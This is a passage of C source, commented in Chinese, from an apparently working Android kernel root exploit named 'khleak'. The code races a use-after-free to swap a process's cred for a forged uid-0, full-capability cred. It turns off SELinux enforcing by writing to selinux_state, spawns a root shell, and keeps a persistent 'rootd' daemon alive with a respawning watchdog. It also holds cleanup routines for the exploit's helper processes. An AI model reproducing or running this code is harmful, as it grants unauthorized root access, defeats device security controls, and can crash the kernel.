				snprintf(fgbuf, sizeof(fgbuf), "%d",
					 g_fsgid_arg);
				argv2[na++] = fgbuf;
			}
			argv2[na++] = (char *)g_exec_path;
			argv2[na] = NULL;
			char *envp[] = {
				"PATH=/sbin:/system/sbin:/system/bin:/system/xbin",
				"HOME=/data/local/tmp",
				"USER=root",
				"TERM=xterm-256color",
				"PS1=# ",
				NULL
			};

			/*
			 * 【必须重入自己，不能直接 exec sh】
			 *
			 * 直接 execve(sh) 的结果：
			 *   permitted = bounding（有）  effective = 0（空）
			 * 因为 sh 没有 file caps，P'(effective) 只看 ambient。
			 * 此时 uid 是 root 但 CAP_DAC_OVERRIDE 不在 effective 里，
			 * 对 /data/local/tmp（0771 shell:shell）就是
			 *   cd 能进（others 有 x）、ls 被拒（others 无 r）。
			 *
			 * 所以：先 exec 自己（拿到 permitted），
			 * 由 root_shell_run() 做 capset + ambient，再 exec 目标。
			 */
			LOG("[cred] 重入自己以补齐 capabilities，再进 %s",
			    g_exec_path);
			execve("/proc/self/exe", argv2, envp);
			ERR("execve(/proc/self/exe root-shell) 失败 errno=%d",
			    errno);
		} else if (g_hold) {
			/*
			 * 【诊断模式】不 execve，而是把进程挂住，
			 * 让另一个 adb shell 能从外面读它的 /proc/<pid>/status，
			 * 确认 cred 真的写进去了。
			 *
			 * 这能区分两种完全不同的「没有 root」：
			 *   A. 写入没生效 —— 外部读到的 Uid 仍是 2000
			 *   B. 写入生效了，但用户在新 shell 里看的（正常现象）
			 */
			LOG("[cred] --hold：进程挂住，pid=%d", (int)getpid());
			LOG("[cred] 在【另一个】adb shell 里验证：");
			LOG("[cred]   cat /proc/%d/status | grep -E 'Uid|Gid|CapEff'",
			    (int)getpid());
			LOG("[cred]   ls -l /proc/%d/ns  # 证明能进 root 才有的路径",
			    (int)getpid());
			LOG("[cred] Ctrl-C 或 kill %d 结束", (int)getpid());
			for (;;) {
				read_ids(&r, &e, &s, &f);
				LOG("[cred] hold: uid=%u euid=%u fsuid=%u", r, e,
				    f);
				sleep(5);
			}
		} else {
			LOG("[cred] 提示：当前进程只有 euid=0，没 exec 也没开 rootd。");
			LOG("[cred]   要 root shell：khleak root");
			LOG("[cred]   要常驻 rootd ：khleak root --daemon");
		}
		return 0;
	}
	ERR("[cred] 提权%s：uid=%u euid=%u fsuid=%u",
	    all_ok ? "部分成功" : "失败", r, e, f);
	return 1;
}

/*
 * 扫 /proc，数出本工程遗留的 helper 进程。
 *
 * 用途：回答“现在能跑吗”。残留的 locker/killer 会各自吃掉一个核，
 * 使 killer 的 ESRCH 轮询与 tgkill 被延迟到毫秒级 ——
 * 于是 SIGKILL 落到 exec_mmap 之后，0x506c 已执行，del(head!=0)=0，
 * 表现为“页抢到了、僵尸也 SIGKILL 了、comm 就是不变”。
 */
/*
 * 扫 /proc，**清理并报告**本工程遗留的 helper 进程。
 *
 * ###############################################################
 * #  为什么必须清理                                              #
 * #                                                             #
 * #  残留的 locker 会一直做 120MB 的 mprotect。它们的父进程      #
 * #  （race_child）已经死了 → PPID=1，被 init 收养 → 软重启     #
 * #  【杀不到它们】，而那些 mprotect 会持续抢 mmap_lock。       #
 * #                                                             #
 * #  你们的 FINDINGS.md 里已记录：叠几轮就整机死机（watchdog）。 #
 * #  很可能就是那次“软重启变硬重启”的诱因。                   #
 * ###############################################################
 *
 * 【安全边界 —— 非常保守】
 *
 *   只杀  comm == "khl-locker" 或 "khrkill"
 *   且    PPid == 1（父进程已死，真正的孤儿）
 *
 * 明确【不杀】：
 *   khleak        主程序（可能在别的终端里正在跑）
 *   khleak-rootd  rootd，杀掉会丢提权能力
 *   khl-holder    cred 指向 socket 页，杀掉可能 cred.c BUG
 *
 * 这就是为什么先给 locker 改名：旧代码里 locker 也叫 "khleak"，
 * 与主程序同名，根本无法安全区分。
 *
 * 【为何不影响成功率】
 *   本函数在 plant_run 最开头调用 —— 在 race_ipc_alloc()、
 *   开 trace、fork 之前。离 mprotect 临界区、killer 的 ESRCH
 *   轮询无穷远，不碰任何时序。
 *
 * 返回：被清理（或仍存活）的个数
 */
static int report_orphans(int do_kill)
{
	DIR *d = opendir("/proc");
	struct dirent *de;
	int nlock = 0, nkill = 0, killed = 0, failed = 0;
	long my_tgid = (long)getpid();

	if (!d)
		return 0;

	while ((de = readdir(d))) {
		char path[64], buf[96], tb[96];
		const char *name;
		FILE *fp;
		long tgid = -1, ppid = -1;
		int is_killer;

		if (de->d_name[0] < '0' || de->d_name[0] > '9')
			continue;

		/* 读 comm */
		snprintf(path, sizeof(path), "/proc/%s/comm", de->d_name);
		fp = fopen(path, "r");
		if (!fp)
			continue;
		name = fgets(buf, sizeof(buf), fp);
		fclose(fp);
		if (!name)
			continue;
		buf[strcspn(buf, "\r\n")] = '\0';

		/*
		 * 只认这两个名字。
		 * "khleak" / "khleak-rootd" / "khl-holder" 一律跳过。
		 */
		if (!strcmp(buf, "khrkill"))
			is_killer = 1;
		else if (!strcmp(buf, "khl-locker"))
			is_killer = 0;
		else
			continue;

		/* 读 Tgid 与 PPid */
		snprintf(path, sizeof(path), "/proc/%s/status", de->d_name);
		fp = fopen(path, "r");
		if (fp) {
			while (fgets(tb, sizeof(tb), fp)) {
				if (!strncmp(tb, "Tgid:", 5))
					tgid = strtol(tb + 5, NULL, 10);
				else if (!strncmp(tb, "PPid:", 5))
					ppid = strtol(tb + 5, NULL, 10);
			}
			fclose(fp);
		}

		/* 排掉自己的线程 */
		if (tgid > 0 && tgid == my_tgid)
			continue;

		/*
		 * 【只杀孤儿 —— 但“孤儿”要看到祖父层】
		 *
		 * locker/killer 的父进程是 race_child，不是 khleak 主进程。
		 * 所以它们自己的 PPid 通常 = race_child 的 pid（≠1）。
		 *
		 * 判据：
		 *   ① PPid == 1                    —— 直接是孤儿
		 *   ② race_child 自己也孤儿了      —— 祖父 PPid == 1
		 *
		 * ② 能抓到“主进程已死但 race_child 还 pause 住”的情况
		 * （旧二进制就是这个行为，新版 race_child 已会自退）。
		 *
		 * 自己正在跑的 race_child 其 PPID 是本 khleak 的 pid（≠1），
		 * 所以本轮的 helper 绝不会被误杀。
		 */
		if (ppid != 1) {
			char pp[64], pb[96];
			FILE *pf;
			long gppid = -1;

			if (ppid <= 0)
				continue;
			snprintf(pp, sizeof(pp), "/proc/%ld/status", ppid);
			pf = fopen(pp, "r");
			if (!pf)
				continue;	/* 父进程已不存在，下一轮会说 */
			while (fgets(pb, sizeof(pb), pf)) {
				if (!strncmp(pb, "PPid:", 5)) {
					gppid = strtol(pb + 5, NULL, 10);
					break;
				}
			}
			fclose(pf);
			if (gppid != 1)
				continue;	/* 祖父健在 → 是本轮的 helper */
		}

		if (is_killer)
			nkill++;
		else
			nlock++;

		if (!do_kill)
			continue;

		{
			int pid = atoi(de->d_name);

			if (kill(pid, SIGKILL) == 0)
				killed++;
			else
				failed++;
		}
	}
	closedir(d);

	if (nlock > 0 || nkill > 0) {
		if (do_kill)
			LOG("[orphan] 清理：khl-locker=%d khrkill=%d，"
			    "成功 %d 失败 %d",
			    nlock, nkill, killed, failed);
		else
			LOG("[orphan] 发现残留：khl-locker=%d khrkill=%d",
			    nlock, nkill);

		if (failed > 0)
			ERR("[orphan] %d 个杀不掉（EPERM）——用 KSU 的 su 杀",
			    failed);

		if (do_kill) {
			/* 给它们一点时间真的死掉，免得叠到本轮 */
			usleep(400000);
			LOG("[orphan] 已清理，环境现在应该干净");
		}
	} else {
		LOG("[orphan] 无残留，环境干净");
	}

	return nlock + nkill;
}

/*
 * plant_clean -- 清理全部残留。唯一的清理入口，没有 --all 之分。
 *
 * ###############################################################
 * #  一次做完全部：                                              #
 * #    locker/killer → tracefs → holder 诊断 → 本工具进程      #
 * #    → 目录权限 → 最后停 rootd                                #
 * #                                                             #
 * #  推荐调用（在 KSU 提权之后）：                                #
 * #    adb shell su -c "/data/local/tmp/khleak clean"             #
 * #                                                             #
 * #  为什么用 su -c 而不要先进 root shell：                       #
 * #    root shell 是 rootd 的 fork 子进程，输出要经              #
 * #    pty → relay → socket → adb 四层。停 rootd 时整段拆除，   #
 * #    输出可能整体丢弃（实测“一行都没打印”）。                 #
 * #    su -c 走 socket，不会断任何东西。                        #
 * ###############################################################
 *
 * 安全边界：
 *   locker/killer：只杀 comm 精确等于 "khl-locker" / "khrkill" 的。
 *   rootd/khleak：先报告，若自己是 uid=0（KSU su）则直接 SIGKILL；
 *                若自己是 uid=2000，则提示用 su -c（注意 pkill 不要加 -f）。
 *   holder：永不杀 —— 它的 cred 指向 socket 页，杀掉可能 kernel BUG。
 */
int plant_clean(void)
{
	DIR *d;
	struct dirent *de;
	long my_tgid = (long)getpid();
	int nlock = 0, nkill = 0, killed = 0, failed = 0;
	int alive = 0;

	LOG("=== khleak clean ===");
	LOG("uid=%u euid=%u", (unsigned)getuid(), (unsigned)geteuid());

	/*
	 * ###############################################################
	 * #  【唯一的清理入口】                                          #
	 * #                                                             #
	 * #  不做 --all 区分：一次就把所有东西清掉                        #
	 * #    locker/killer → tracefs → holder 诊断 → 本工具进程  #
	 * #    → 目录权限 → rootd                                    #
	 * #                                                             #
	 * #  【rootd 必须最后停】                                        #
	 * #  如果从 root shell 里跑，那个 shell 是 rootd 的子进程，    #
	 * #  rootd 一死 shell 就收到 SIGHUP，滞留在 pty/relay 里的      #
	 * #  输出会整体丢弃 —— 会看到“一行都没打印”。                 #
	 * #  所以：先把报告全打印完、flush、再延迟 2 秒，最后才停。      #
	 * #                                                             #
	 * #  【推荐调用方式】                                            #
	 * #   adb shell su -c "/data/local/tmp/khleak clean"              #
	 * #  一次性形式走 socket，不会断 shell，输出也稳定。            #
	 * #  而且 uid=0 时本命令会直接 SIGKILL rootd，不需要你手敲 kill。 #
	 * ###############################################################
	 */

	/* ① 扫 /proc，杀 khl-locker / khrkill */
	d = opendir("/proc");
	if (!d) {
		ERR("[clean] 无法读 /proc errno=%d", errno);
		return 1;
	}

	while ((de = readdir(d))) {
		char path[64], buf[96], tb[96];
		const char *name;
		FILE *fp;
		long tgid = -1;
		int pid;
		int is_killer;

		if (de->d_name[0] < '0' || de->d_name[0] > '9')
			continue;
		pid = atoi(de->d_name);
		if (pid <= 0 || (long)pid == my_tgid)
			continue;

		snprintf(path, sizeof(path), "/proc/%d/comm", pid);
		fp = fopen(path, "r");
		if (!fp)
			continue;
		name = fgets(buf, sizeof(buf), fp);
		fclose(fp);
		if (!name)
			continue;
		buf[strcspn(buf, "\r\n")] = '\0';

		/* 只认这两个名字；khleak / khleak-rootd / khl-holder 全部跳过 */
		if (!strcmp(buf, "khrkill"))
			is_killer = 1;
		else if (!strcmp(buf, "khl-locker"))
			is_killer = 0;
		else
			continue;

		/* 排掉自己 tgid 内的线程 */
		snprintf(path, sizeof(path), "/proc/%d/status", pid);
		fp = fopen(path, "r");
		if (fp) {
			while (fgets(tb, sizeof(tb), fp)) {
				if (!strncmp(tb, "Tgid:", 5)) {
					tgid = strtol(tb + 5, NULL, 10);
					break;
				}
			}
			fclose(fp);
		}
		if (tgid == my_tgid)
			continue;

		if (is_killer)
			nkill++;
		else
			nlock++;

		if (kill(pid, SIGKILL) == 0)
			killed++;
		else
			failed++;
	}
	closedir(d);

	if (nlock || nkill) {
		LOG("[clean] 发现 khl-locker=%d khrkill=%d → 已杀 %d，失败 %d",
		    nlock, nkill, killed, failed);
		if (failed)
			ERR("[clean] %d 个杀不掉（EPERM）", failed);
	} else {
		LOG("[clean] 无 locker/killer 残留");
	}

	/* ① 确认它们真的消失：locker 可能要几百 ms 才能从 120MB mprotect 出来 */
	{
		int round;

		for (round = 0; round < 30 && (nlock || nkill); round++) {
			int left = 0;

			usleep(100000);
			d = opendir("/proc");
			if (!d)
				break;
			while ((de = readdir(d))) {
				char path[64], buf[96], nm[64];
				FILE *fp;

				if (de->d_name[0] < '0' || de->d_name[0] > '9')
					continue;
				snprintf(path, sizeof(path), "/proc/%s/comm",
					 de->d_name);
				fp = fopen(path, "r");
				if (!fp)
					continue;
				if (fgets(buf, sizeof(buf), fp)) {
					buf[strcspn(buf, "\r\n")] = '\0';
					snprintf(nm, sizeof(nm), "%s", buf);
					if (!strcmp(nm, "khl-locker") ||
					    !strcmp(nm, "khrkill"))
						left++;
				}
				fclose(fp);
			}
			closedir(d);
			if (!left)
				break;
			alive = left;
		}
		if (alive)
			ERR("[clean] 仍有 %d 个未退出（正在 mprotect？稍后再试）",
			    alive);
		else
			LOG("[clean] locker/killer 已全部退出");
	}

	/* ② 清 tracefs 探针/事件 */
	trace_cleanup_all();
	LOG("[clean] tracefs 探针已清");

	/*
	 * ③ 【诊断：holder 是否异常常驻】
	 *
	 * ###########################################################
	 * #  为什么需要这个                                          #
	 * #                                                         #
	 * #  holder 的 task->cred 被 UAF 换成了假 cred，            #
	 * #  而假 cred 的 ids 全是 0、caps 是 FULLCAP。             #
	 * #  => 只要 holder 还在，它就是一个【uid=0 + FULLCAP】进程。#
	 * #                                                         #
	 * #  正常情况它把持页权交给 rootd 后自己退出（PPID 变 1）。  #
	 * #  但如果主进程先死了（su 被 exit / adb 断开），          #
	 * #  holder 会走常驻分支，于是残留一个高权进程。            #
	 * #                                                         #
	 * #  【判定方法】不能直接 grep，要看 rootd 的 PPID：          #
	 * #    rootd PPID == 1  → holder 已退出，正常               #
	 * #    rootd PPID != 1  → 那个父进程就是残留的 holder       #
	 * #  （rootd 是 holder fork 的孙子，execve 不改 pid）      #
	 * #                                                         #
	 * #  注意：绝不要 kill holder —— 它是唯一“不能杀”的进程。   #
	 * ###########################################################
	 */
	{
		DIR *hd = opendir("/proc");
		struct dirent *hde;
		int holder_found = 0;
		int holder_pid = -1;
		int rootd_ppid = -1;

		if (hd) {
			while ((hde = readdir(hd))) {
				char path[64], tb[128];
				char nm[64] = "";
				long ppid = -1;
				FILE *fp;
				int pid;
				int is_holder = 0, is_zombie = 0;

				if (hde->d_name[0] < '0' ||
				    hde->d_name[0] > '9')
					continue;
				pid = atoi(hde->d_name);
				if (pid <= 0)
					continue;

				snprintf(path, sizeof(path),
					 "/proc/%d/comm", pid);
				fp = fopen(path, "r");
				if (!fp)
					continue;
				if (fgets(tb, sizeof(tb), fp)) {
					tb[strcspn(tb, "\r\n")] = '\0';
					snprintf(nm, sizeof(nm), "%s", tb);
				}
				fclose(fp);

				/*
				 * 【只认两类，且必须是非僵尸】
				 *
				 * 旧代码把“rootd 的 PPID != 1”当成“holder 残留”，
				 * 这是错的：rootd 会为每个连接 fork 子进程（进程名继承
				 * khleak-rootd），而且 rootd 死掉后这些子进程会短暂
				 * 以僵尸形式挂在那里，它们的 PPID 就是已死的 rootd。
				 * 结果：明明 holder 早就退了，却报“检出异常残留”。
				 *
				 * 正确判据：只有【活着的 comm == khl-holder】才算残留。
				 */
				is_holder = !strcmp(nm, "khl-holder");
				if (!is_holder && strcmp(nm, "khleak-rootd"))
					continue;

				/* 一次读 status，同时拿 PPid 与 State */
				snprintf(path, sizeof(path),
					 "/proc/%d/status", pid);
				fp = fopen(path, "r");
				if (!fp)
					continue;
				while (fgets(tb, sizeof(tb), fp)) {
					if (!strncmp(tb, "PPid:", 5))
						ppid = strtol(tb + 5, NULL, 10);
					else if (!strncmp(tb, "State:", 6) &&
						 tb[7] == 'Z')
						is_zombie = 1;
				}
				fclose(fp);

				if (is_holder && !is_zombie) {
					holder_found = 1;
					holder_pid = pid;
				}

				if (!is_holder && !is_zombie && ppid != 1)
					rootd_ppid = (int)ppid;
			}
			closedir(hd);
		}

		LOG("");
		if (holder_found) {
			ERR("[clean] ⚠ 检出异常残留：holder 没退出，pid=%d",
			    holder_pid);
			ERR("[clean]   holder 的 cred 是伪造 cred，"
			    "所以它现在是【uid=0 + FULLCAP】进程");
			ERR("[clean]   ✗ 不要 kill 它：它在 exit_files 阶段会释放"
			    "承载假 cred 的页，紧接着 kfree 非 slab 地址 → kernel BUG");
			ERR("[clean]   它每 1 秒一次 waitpid + sleep，不再做其它事："
			    "日常稳定，但下次提权前请硬重启");
			alive = 1;
		} else {
			LOG("[clean] holder 已正常退出（无残留）");
			if (rootd_ppid > 0)
				LOG("[clean] 提示：存活的 rootd 的 PPID=%d 不是 1，"
				    "但未发现 khl-holder，属正常（rootd 的子进程）",
				    rootd_ppid);
		}
	}

	/*
	 * ④ 报告/清理我们的进程（按 comm 过滤，不看 uid）
	 *
	 * ###############################################################
	 * #  【为什么 pkill -f khleak-rootd 一个都杀不到】               #
	 * #                                                             #
	 * #  rootd 是 execve("/proc/self/exe") 起来的，argv 是           #
	 * #    { "khleak", "rootd", NULL }                             #
	 * #  所以 /proc/<pid>/cmdline 是 "khleak<NUL>rootd<NUL>"，       #
	 * #  ps 里显示为 "khleak rootd"（空格）。                      #
	 * #                                                             #
	 * #  pkill -f 匹配 cmdline，所以 "khleak-rootd"（连字符）        #
	 * #  【零匹配】→ 退出码 1，且不报错，看上去就像“root 也杀不掉”。 #
	 * #                                                             #
	 * #  正确写法：                                                  #
	 * #    pkill -9 khleak-rootd         ← 不带 -f，匹配 comm       #
	 * #    kill -9 <pid>...              ← 最直接                    #
	 * ###############################################################
	 *
	 * 另外：rootd 的 handle_client 子进程继承 comm = "khleak-rootd"，
	 * 所以 ps 里可能看到两个。已在 rootd_run 里用 SIGCHLD=SIG_IGN
	 * 让内核直接回收，不再产生僵尸。
	 */
	{
		int live_pid[16];
		char live_nm[16][32];
		int nlive = 0;
		int nzombie = 0;

		d = opendir("/proc");
		if (d) {
			while ((de = readdir(d)) && nlive < 16) {
				char path[64], tb[128], nm[32] = "";
				FILE *fp;
				int pid, is_zombie = 0;

				if (de->d_name[0] < '0' ||
				    de->d_name[0] > '9')
					continue;
				pid = atoi(de->d_name);
				if (pid <= 0 || (long)pid == my_tgid)
					continue;

				snprintf(path, sizeof(path),
					 "/proc/%d/comm", pid);
				fp = fopen(path, "r");
				if (!fp)
					continue;
				if (fgets(tb, sizeof(tb), fp)) {
					tb[strcspn(tb, "\r\n")] = '\0';
					snprintf(nm, sizeof(nm), "%s", tb);
				}
				fclose(fp);

				/* 只认本工具的命名前缀 */
				if (strncmp(nm, "khl-", 4) &&
				    strcmp(nm, "khleak") &&
				    strcmp(nm, "khleak-rootd"))
					continue;

				/* 区分僵尸 */
				snprintf(path, sizeof(path),
					 "/proc/%d/status", pid);
				fp = fopen(path, "r");
				if (fp) {
					while (fgets(tb, sizeof(tb), fp)) {
						if (!strncmp(tb, "State:", 6) &&
						    tb[7] == 'Z')
							is_zombie = 1;
					}
					fclose(fp);
				}
				if (is_zombie) {
					nzombie++;
					continue;
				}

				snprintf(live_nm[nlive], sizeof(live_nm[nlive]),
					 "%s", nm);
				live_pid[nlive++] = pid;
			}
			closedir(d);
		}

		LOG("");
		if (nzombie > 0)
			LOG("[clean] 另有 %d 个僵尸（不管它们，rootd 死后由 init 回收）",
			    nzombie);

		if (nlive > 0) {
			LOG("[clean] 仍有 %d 个本工具的存活进程：", nlive);
			for (int i = 0; i < nlive; i++)
				LOG("[clean]   pid=%-6d %s", live_pid[i],
				    live_nm[i]);

			/*
			 * 【自己是 uid 0 就直接杀】
			 * 比如你在 KSU 的 su 里跑 clean，本来就有 CAP_KILL。
			 *
			 * 注意：不能在这里直接 return，否则会跳过后面的
			 * 目录权限恢复与停 rootd 逻辑。
			 */
			if (getuid() == 0) {
				int nk = 0;

				for (int i = 0; i < nlive; i++) {
					if (kill(live_pid[i], SIGKILL) == 0)
						nk++;
				}
				LOG("[clean] 以 uid=0 运行，已直接 SIGKILL %d/%d",
				    nk, nlive);
				/*
				 * 【watchdog】rootd 现在带一个 watchdog：daemon
				 * 一死它就在 ≤1 s 内 execv(/proc/self/exe)
				 * 重新成为 rootd。所以单轮 SIGKILL 可能留下一个
				 * 新生 rootd。这里重复【全新扫描 + 补刀】最多
				 * 3 轮，等待时间 > watchdog 周期（1 s）。
				 * 要彻底停 rootd 仍建议优先：
				 *   khleak rootd-stop   （socket Q → 优雅关闭，
				 *                         rootd 自己先杀 watchdog）
				 */
				{
					int round;

					for (round = 0; round < 3; round++) {
						DIR *d2;
						struct dirent *de2;
						int still = 0;

						usleep(round ? 1200000 :
							       300000);
						d2 = opendir("/proc");
						if (!d2)
							break;
						while ((de2 = readdir(d2))) {
							char p2[64], tb2[96];
							FILE *f2;
							int pid2, z = 0;

							if (de2->d_name[0] <
								    '0' ||
							    de2->d_name[0] >
								    '9')
								continue;
							pid2 = atoi(
								de2->d_name);
							if (pid2 <= 0 ||
							    (long)pid2 ==
								    my_tgid)
								continue;
							snprintf(p2, sizeof(p2),
								 "/proc/%d/comm",
								 pid2);
							f2 = fopen(p2, "r");
							if (!f2)
								continue;
							if (!fgets(tb2,
								   sizeof(tb2),
								   f2)) {
								fclose(f2);
								continue;
							}
							fclose(f2);
							tb2[strcspn(tb2,
								    "\r\n")] =
								'\0';
							if (strncmp(tb2,
								    "khl-",
								    4) &&
							    strcmp(tb2,
								   "khleak") &&
							    strcmp(tb2,
								   "khleak-rootd"))
								continue;
							snprintf(p2, sizeof(p2),
								 "/proc/%d/status",
								 pid2);
							f2 = fopen(p2, "r");
							if (!f2)
								continue;
							while (fgets(tb2,
								     sizeof(tb2),
								     f2)) {
								if (!strncmp(
								    tb2,
								    "State:",
								    6) &&
								    tb2[7] ==
								    'Z')
									z = 1;
							}
							fclose(f2);
							if (z)
								continue;
							(void)kill(pid2,
								   SIGKILL);
							still++;
						}
						closedir(d2);
						if (!still) {
							if (round)
								LOG("[clean] watchdog 补刀 %d 轮后已全部退出",
								    round);
							else
								LOG("[clean] 已全部退出");
							break;
						}
						if (round == 2) {
							ERR("[clean] 仍有 %d 个未退出（watchdog 竞态？）",
							    still);
							alive = 1;
						}
					}
				}
			} else {
				ERR("[clean] 本进程是 uid %u，没有 CAP_KILL，杀不掉 rootd",
				    (unsigned)getuid());
				ERR("[clean] 用下面任一方式（注意：不要加 -f）:");
				{
					char cmd[256];
					int off = snprintf(cmd, sizeof(cmd),
							   "kill -9");

					for (int i = 0; i < nlive &&
						    off < (int)sizeof(cmd) - 12;
					     i++)
						off += snprintf(
							cmd + off,
							sizeof(cmd) - off, " %d",
							live_pid[i]);
					ERR("[clean]   %s", cmd);
				}
				ERR("[clean] 或：pkill -9 khleak-rootd"
				    "（不加 -f，匹配 comm）");
				ERR("[clean] ⚠ pkill -f khleak-rootd 会零匹配："
				    "rootd 的 cmdline 是 \"khleak rootd\"（空格）");
				alive = 1;
			}
		} else {
			LOG("[clean] 无存活的 khleak 进程");
		}
	}

	LOG("");
	LOG("[clean] 完成%s", alive ? "（仍有残留，见上）" : "，环境干净");

	/*
	 * 【恢复 /data/local/tmp 权限】
	 *
	 * 这一步必须在所有扫描完成之后（扫描要读 /proc，与目录权限无关，
	 * 但保持“先报告后修改”的原则）。
	 */
	(void)plant_restore_tmp();

	/*
	 * 【最后一步：停 rootd】
	 *
	 * 放最后是为了让上面所有输出先出去。
	 * 推荐用一次性形式调用，避免断自己的 shell：
	 *   adb shell su -c "/data/local/tmp/khleak clean"
	 *
	 * ###############################################################
	 * #  【曾经的 bug：总是说“2 秒后停止 rootd”】                    #
	 * #                                                             #
	 * #  下面的探测循环漏了 `pid == 自己` 这个排除条件。            #
	 * #  而我们自己的 comm 就是 "khleak"，于是：                     #
	 * #    永远探测到“存活” → 永远走停止分支 → 白等 2 秒           #
	 * #    → rootd_stop() 发现 socket 不可达、进程也找不到          #
	 * #    → 打出“没找到 rootd”，看上去像没杀掉                      #
	 * #                                                             #
	 * #  实际 rootd 在步骤 ④ 就已经被 SIGKILL 了（日志里的           #
	 * #  “已全部退出”），后面的打印全是假警报。                      #
	 * ###############################################################
	 */
	{
		int rootd_alive = 0;
		long self = (long)getpid();
		DIR *rd = opendir("/proc");

		if (rd) {
			struct dirent *rde;

			while ((rde = readdir(rd))) {
				char path[64], tb[96];
				FILE *fp;
				int pid, is_zombie = 0;

				if (rde->d_name[0] < '0' ||
				    rde->d_name[0] > '9')
					continue;
				pid = atoi(rde->d_name);

				/* 【关键】必须排除自己 —— 我们自己的 comm 就是 "khleak" */
				if (pid <= 0 || (long)pid == self)
					continue;

				snprintf(path, sizeof(path),
					 "/proc/%d/comm", pid);
				fp = fopen(path, "r");
				if (!fp)
					continue;
				if (!fgets(tb, sizeof(tb), fp)) {
					fclose(fp);
					continue;
				}
				fclose(fp);
				tb[strcspn(tb, "\r\n")] = '\0';

				if (strcmp(tb, "khleak-rootd") &&
				    strcmp(tb, "khleak"))
					continue;

				/* 僵尸等于已死，不算存活 */
				snprintf(path, sizeof(path),
					 "/proc/%d/status", pid);
				fp = fopen(path, "r");
				if (fp) {
					while (fgets(tb, sizeof(tb), fp)) {
						if (!strncmp(tb, "State:", 6) &&
						    tb[7] == 'Z')
							is_zombie = 1;
					}
					fclose(fp);
				}
				if (!is_zombie)
					rootd_alive = 1;
			}
			closedir(rd);
		}

		if (!rootd_alive) {
			/* 到这里说明前面的步骤（uid=0 直接 SIGKILL）已经清完了 */
			rootd_remove_logfile();
			LOG("[clean] rootd 已不在运行");
			return alive ? 1 : 0;
		}

		fflush(stdout);
		fflush(stderr);
		LOG("");
		LOG("[clean] 2 秒后停止 rootd"
		    "（若你是从 root shell 执行，该 shell 会断开）…");
		fflush(stdout);
		fflush(stderr);
		sleep(2);

		(void)rootd_stop();
		usleep(300000);
	}

	return alive ? 1 : 0;
}

int plant_run(uint64_t slide, uint64_t task, const char *target_kind,
	      int attempts)
{
	int ok = 0;
	int hazard = 0;
	uint64_t target = 0;
	int plant_cred = 0;

	/*
	 * 【第一件事：查本次开机的累计负载】
	 * 必须在任何 mprotect / fork 之前 —— 超限时一行都不应该跑。
	 * 这是“停手并提醒重启”的实际执行点。
	 */
	if (kh_boot_load_exceeded())
		return 3;

	plant_mark_start();
	g_slide = slide;
	g_task = task;

	LOG("=== plant (stage D) ===");
	LOG("slide=0x%" PRIx64 " task=0x%" PRIx64, slide, task);
	LOG("target=%s attempts=%d carrier_len=%d", target_kind, attempts,
	    g_carrier_len);
	LOG("uid=%u", (unsigned)getuid());
	read_enforce();
	/*
	 * 【位置很关键】在 race_ipc_alloc / 开 trace / fork 之前。
	 * 这里不碰任何时序，只把上一轮遗留的孤儿清掉，
	 * 避免 120MB mprotect 叠到本轮。
	 */
	(void)report_orphans(1);

	race_ipc_alloc();
	race_set_self("/proc/self/exe");

	/* 清掉可能残留的 disable_event，否则事件一开就被关 */
	trigger_purge("kmem", "kmem_cache_alloc");
	trigger_purge("kmem", "mm_page_alloc");
	trigger_purge("kmem", "mm_page_free");
	trigger_dump();

	if (!strcmp(target_kind, "comm")) {
		/* 零风险验证：让 rb_erase 把 task->comm 首字节写成 0 */
		target = g_task + MIRO_TASK_COMM;
		plant_cred = 0;
		LOG("[comm] 目标 = task+comm = 0x%" PRIx64, target);
	} else if (!strcmp(target_kind, "selinux")) {
		target = slide_addr(MIRO_LINK_SELINUX_STATE) +
			 ((int64_t)g_selinux_off - 7);
		plant_cred = 0;
		LOG("[selinux] selinux_state = 0x%" PRIx64
		    "  enforcing 假定 @+%d  写窗口 = 0x%" PRIx64,
		    slide_addr(MIRO_LINK_SELINUX_STATE), g_selinux_off,
		    target);
	} else if (!strcmp(target_kind, "cred")) {
		/*
		 * 不要求调用方给 task_struct：fake-cred 路径会在 start_holder()
		 * 里用 __set_task_comm 自校验地取 holder 自己的 task。
		 * 传进来的那个（leak_task）只给 --target comm 用。
		 */
		if (!g_task)
			LOG("[cred] 未传入 task_struct，由 holder 自行获取");
		/*
		 * 【提权前必须先关 SELinux】
		 *
		 * 假 cred 的 cred->security 指向页内全零 blob（SID=0）。
		 * enforce=1 时 holder 的 fork/write 会被 AVC 拒，
		 * 表现为卡在唤醒后无回应（实测过）。
		 *
		 * 所以先自己跑一轮 selinux，不依赖用户记得先执行。
		 */
		if (read_enforce_num() == 1) {
			LOG("");
			LOG("[selinux] enforce=1，提权前先关");
			if (plant_run(slide, task, "selinux", 8)) {
				ERR("[selinux] 关闭失败（继续尝试，但可能被拦）");
				ERR("[selinux] 建议先单独跑："
				    "khleak plant --target selinux --attempts 8");
			} else {
				LOG("[selinux] 现在是 permissive");
			}
		}

		/*
		 * 两种提权路径：
		 *   g_fake_cred = 1（默认）→ 伪造完整 cred，拿到 FULLCAP
		 *   g_fake_cred = 0        → 零写 id 槽，只能 uid=0、无 caps
		 */
		/*
		 * 【lagos】fake-cred necesita el oráculo kprobe sobre
		 * __set_task_comm (autoverificación del holder). Si
		 * kprobe_events no es escribible —el DAC 0640
		 * root:readtracefs sobrevive a SELinux permissive— no hay
		 * oráculo: fallback a la ruta de cero-escritura, que sólo
		 * necesita la dirección del cred (records kmem) y completa
		 * el resto de ids con setresuid una vez uid==0.
		 */
		if (g_fake_cred &&
		    access(MIRO_KPROBE_EVENTS, W_OK) != 0) {
			LOG("[cred] kprobe_events no escribible: fake-cred "
			    "(FULLCAP) no disponible sin kprobes");
			LOG("[cred] fallback a zero-cred (uid=0, sin caps)");
			g_fake_cred = 0;
		}
		if (g_fake_cred)
			return plant_fake_creds(attempts);
		return plant_zero_creds(attempts, g_exec_sh);
	} else {
		ERR("未知 target: %s（comm / selinux / cred）", target_kind);
		return 2;
	}

	for (int i = 1; i <= (g_sweep ? 24 : attempts) && !ok; i++) {
		char comm[64];

		if (plant_over_budget()) {
			ERR("[budget] 已跑 %d 秒，超过预算 %d 秒，中止。",
			    plant_elapsed_s(), g_budget_s);
			ERR("[budget] 这是防死机的硬限制：长时间 3 核满载 mprotect");
			ERR("[budget] 会让 watchdog 卡死。要跑更多轮，分段多次执行。");
			ERR("[budget] ★ 现在最好【重启手机】再继续，不要立刻重跑。");
			ERR("[budget] 预算计算的起点是【整条命令】开始，不是每个阶段。");
			break;
		}

		if (g_sweep)
			g_phase = i - 1;
